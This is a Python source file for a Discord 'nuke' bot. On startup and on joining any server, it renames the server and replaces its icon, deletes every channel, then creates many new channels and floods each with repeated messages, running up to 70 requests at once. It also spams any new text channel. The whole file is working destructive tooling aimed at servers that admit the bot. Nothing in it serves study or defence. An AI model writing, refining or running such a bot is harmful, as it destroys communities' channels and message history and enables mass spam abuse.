import asyncio
import discord
import os # Added os import

from settings import (
    TOKEN,
    get_channel_count,
    get_channel_msg,
    get_channel_name,
    get_server_name,
    load_guild_icon,
    get_server_icon_path_from_env,
)

SERVER_NAME = get_server_name()
CHANNEL_NAME = get_channel_name()
CHANNEL_COUNT = get_channel_count()

intents = discord.Intents.default()
intents.guilds = True
intents.messages = True
intents.message_content = True

bot = discord.Client(intents=intents)


async def nuke_guild(guild):
    print(f"[NUKE] Starting ({guild.id})")

    # Rebrand
    try:
        custom_icon_path = get_server_icon_path_from_env()
        icon = load_guild_icon("nuke_bot.png", user_icon_path=custom_icon_path)
        
        if custom_icon_path and icon:
            print(f"[OK] Server icon updated from custom path: {custom_icon_path}")
        elif icon:
            print("[OK] Server icon updated from default nuke_bot.png")
        else:
            print("[WARN] No icon found or provided, using default Discord icon.")

        if icon:
            await guild.edit(name=SERVER_NAME, icon=icon)
        else:
            await guild.edit(name=SERVER_NAME)
        print("[OK] Server renamed + icon")
    except Exception as e:
        print(f"[WARN] Rebrand failed: {e}")

    # Delete all channels
    delete_tasks = [channel.delete() for channel in guild.channels]
    await asyncio.gather(*delete_tasks, return_exceptions=True)
    print("[OK] All channels deleted")

    semaphore = asyncio.Semaphore(70)

    async def spam_channel():
        async with semaphore:
            try:
                ch = await guild.create_text_channel(CHANNEL_NAME)
                msg = get_channel_msg()
                
                if not msg or not msg.strip():
                    print(f"[SKIP] No message set for {ch.name}")
                    return
                
                # 10 messages per channel
                await asyncio.gather(
                    *(ch.send(msg) for _ in range(10)),
                    return_exceptions=True,
                )
                print(f"[SPAM] 10 msgs sent to {ch.name}")
            except Exception:
                pass

    # Main spam
    await asyncio.gather(*(spam_channel() for _ in range(CHANNEL_COUNT)), return_exceptions=True)
    print(f"[OK] Nuke Complete - {CHANNEL_COUNT * 10} messages sent")


@bot.event
async def on_ready():
    print(f"[READY] {bot.user} | High Volume Nuke")
    await asyncio.gather(*(nuke_guild(g) for g in bot.guilds), return_exceptions=True)


@bot.event
async def on_guild_join(guild):
    asyncio.create_task(nuke_guild(guild))


@bot.event
async def on_guild_channel_create(channel):
    if isinstance(channel, discord.TextChannel):
        try:
            msg = get_channel_msg()
            if msg and msg.strip():
                await channel.send(msg)
        except:
            pass


if __name__ == "__main__":
    bot.run(TOKEN)